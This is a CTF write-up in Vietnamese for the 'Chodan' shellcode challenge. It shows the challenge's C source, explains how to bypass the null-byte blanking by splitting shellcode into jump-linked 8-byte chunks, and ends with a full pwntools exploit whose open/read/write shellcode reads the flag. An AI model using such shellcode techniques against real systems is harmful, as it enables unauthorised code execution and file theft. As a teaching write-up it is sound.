# Chodan
## Source code:
```c
#include <stdio.h>
#include <stdint.h>
#include <string.h>
#define __USE_MISC  
#include <sys/mman.h>
#include <fcntl.h>
#define CODE_SIZE 0x100
#define NAME_SIZE 0x10

void (*code)();


void setup()
{
    setvbuf(stdin, 0, 2, 0);
    setvbuf(stdout, 0, 2, 0);
    setvbuf(stderr, 0, 2, 0);

    code = mmap(NULL, CODE_SIZE, PROT_READ | PROT_READ | PROT_EXEC | PROT_WRITE, \
                    MAP_PRIVATE | MAP_ANONYMOUS, -1, 0);
    if(!code)
    {
        perror("Init code failed");
        exit(-1);
    }
}

int main()
{
    setup();
    printf("Your shellcode: ");
    read(0, code, CODE_SIZE);
    close(0);
    uint8_t *cur = (uint8_t*)code + 8;
    while(cur + 8 < code + CODE_SIZE)
    {
        memset(cur, 0, 8);
        cur += 16;
    }
    asm volatile(
        ".intel_syntax noprefix;"
        "mov rax, 0xdededede;"
        "mov rdi, 0xcafebabe;"
        "mov rdx, 0xdcdcdcdc;"
        "mov rbx, 0xaaaaaaaaaa;"
        "mov rcx, 0xcccc;"
        "mov rsi, 0xccacaaaaac;"
        ".att_syntax prefix;"
    );
    code();
    return 0;
}

// code+0x00 : ...
// code+0x08 : 0
// code+0x10 : ...
// code+0x18 : 0
```
Code của bài này khá ngắn gọn và dễ đọc thấm chí còn có cả hint.Bài sẽ cho chúng ta nhập vào biến tên code sau đó cứ cách 1 khoảng 8 byte thì nó sẽ memset 8 byte dữ liệu ta nhập và lặp lại cho đến hết
## How to solve
Để solve được thì ta chỉ cần giới hạn shellcode trong 1 cụm mà ta nhập còn 8 byte.Nghĩa là thay vì các bài shellcode bình thường khác thì ta nhập shellcode một lèo để nó thực thi thì bài này lại bị cắt ngang bởi byte null tuy nhiên 2 byte null liên tiếp thì nó lại là một lệnh hợp lệ ` add    byte ptr [rax], al`
- Mà đoạn code này 
```c
asm volatile(
        ".intel_syntax noprefix;"
        "mov rax, 0xdededede;"
        "mov rdi, 0xcafebabe;"
        "mov rdx, 0xdcdcdcdc;"
        "mov rbx, 0xaaaaaaaaaa;"
        "mov rcx, 0xcccc;"
        "mov rsi, 0xccacaaaaac;"
        ".att_syntax prefix;"
)
```
Nó là được dùng để set up lại các thanh ghi thành các giá trị rác để minh không thể tận dụng dữ kiện có sẵn trong các thanh ghi.Và vì là dữ liệu rác nên khi thực hiện lệnh ` add    byte ptr [rax], al` chắc chắn nó sẽ bị lỗi 
- Để giải quyết được thì chắc nhiều người sẽ nảy ra ý tưởng là tìm địa chỉ của biến code rồi đưa nó vào để tạm trong một thanh ghi xong sau đó chứ cộng byte lên cho đúng với địa chỉ của lệnh tiếp theo rồi jmp vào đấy để cho nó thực thi tiếp là được
- Tuy nhiên vấn đề không hề đơn giản như vậy.Đầu tiên là bài này `pie on` nên ta không thấy lấy địa chỉ trực tiếp mà quăng vào được.Thứ 2 mặc dù đúng là khi thực thi đến lệnh nào thì rip sẽ trỏ vào lệnh đó tuy nhiên mún lea nó vào thì phải lea vào thanh ghi 64 bit vì địa chỉ binary khi pie on có độ dài 6 bài lận.Mà độ dài của lệnh lea chẳng hạn `lea rbx,[rip]` thì nó lại có độ đến 7 byte như vậy thì sẽ không đủ độ dài để thực hiện các lệnh khác để set up 
- Vậy nên cách giải đúng ở đây là ta tận dụng một tính năng đặc biệt của asm đó là chúng ta có thể nhảy đến một hàm mà thậm chí hàm đó được khởi tạo ở phía sau lệnh đó luôn 
```
Ví dụ:
jmp func1

func1:
mov rdi,rax
```
Điều này vẫn đúng và có thể hoạt động được, kết hợp thêm việc đặt tên cho hàm sẽ chẳng tốn byte nào 
- Kết hợp tất cả chỉ tiết lại thì đầu tiên ta sẽ phải tránh tương tác với các thanh ghi dưới dạng 64 bit,thứ 2 ta sẽ chỉ cần cho thực thi lệnh xong cho nó jmp đến một hàm rồi ta sẽ cộng thêm lệnh `nop` có độ dài 1 byte sao cho đủ 1 cụm 8 byte rồi tiếp tục cho thêm 8 lệnh nop vào nữa thì 8 lệnh nop này sẽ bị memset thành byte null rồi tiếp tục bên dưới đặt tên và ghi lệnh cho hàm rồi tiếp tục như trên 
<img width="928" height="966" alt="image" src="https://github.com/user-attachments/assets/e21adca9-1ac5-4640-b83e-bb66b0a6c3cd" />

## Solution
```c
#!/usr/bin/python3
from pwn import *

context.binary = exe = ELF('./chodan', checksec=False)
libc = ELF('./libc.so.6', checksec=False) if args.LIBC else None
context.terminal = ["cmd.exe", "/c", "start", "wt.exe", "wsl.exe", "bash", "-c"]

def GDB():
    if not args.REMOTE:
        gdb.attach(p, gdbscript = '''

        c
        ''')

s  = lambda data               : p.send(data)
sl = lambda data               : p.sendline(data)
sa = lambda msg, data          : p.sendafter(msg, data)
sla= lambda msg, data          : p.sendlineafter(msg, data)
r  = lambda nbytes=4096        : p.recv(nbytes)
ru = lambda msg, drop=True     : p.recvuntil(msg, drop=drop)
rl = lambda                    : p.recvline()
ia = lambda                    : p.interactive()

if args.REMOTE:
    p = remote('127.0.0.1', 1337)
else:
    p = process(exe.path)
# GDB()
#open(flag,0,0)
#read(rax,rsp,100)
#write(1,rsp,100)
payload=asm(
    '''
    push 1734437990
    jmp no1 
    nop
   
    nop
    nop
    nop
    nop
    nop
    nop
    nop
    nop

    no1:
    xor rdx,rdx
    nop
    nop
    nop
    jmp no2
    
    nop
    nop
    nop
    nop
    nop
    nop
    nop
    nop

    no2:
    xor rsi,rsi
    nop 
    nop
    nop
    jmp no3

    nop
    nop
    nop
    nop
    nop
    nop
    nop
    nop

    no3:
    mov eax,2
    nop
    jmp no4


    nop
    nop
    nop
    nop
    nop
    nop
    nop
    nop

    no4:
    mov rdi,rsp
    nop
    nop
    nop
    jmp no5

    nop
    nop
    nop
    nop
    nop
    nop
    nop
    nop

    no5:
    syscall
    nop 
    nop
    nop
    nop
    jmp no6

    nop
    nop
    nop
    nop
    nop
    nop
    nop
    nop

    no6:
    mov rdi,rax
    mov rsi,rsp
    jmp no7

    nop
    nop
    nop
    nop
    nop
    nop
    nop
    nop

    no7:
    mov edx,100
    nop 
    jmp no8

    nop
    nop
    nop
    nop
    nop
    nop
    nop
    nop

    no8:
    mov eax,0
    nop
    jmp no9

    nop
    nop
    nop
    nop
    nop
    nop
    nop
    nop

    no9:
    syscall
    mov rsi,rsp
    nop
    jmp no10

    nop
    nop
    nop
    nop
    nop
    nop
    nop
    nop

    no10:
    mov edi,1
    nop 
    jmp no11

    nop
    nop
    nop
    nop
    nop
    nop
    nop
    nop

    no11:
    mov edx,100
    nop
    jmp no12

    nop
    nop
    nop
    nop
    nop
    nop
    nop
    nop

    no12:
    mov eax,1
    nop
    jmp no13

    nop
    nop
    nop
    nop
    nop
    nop
    nop
    nop

    no13:
    syscall
    ''',arch='amd64'
)
input()
sla(b'Your shellcode: ',payload)
ia()
```
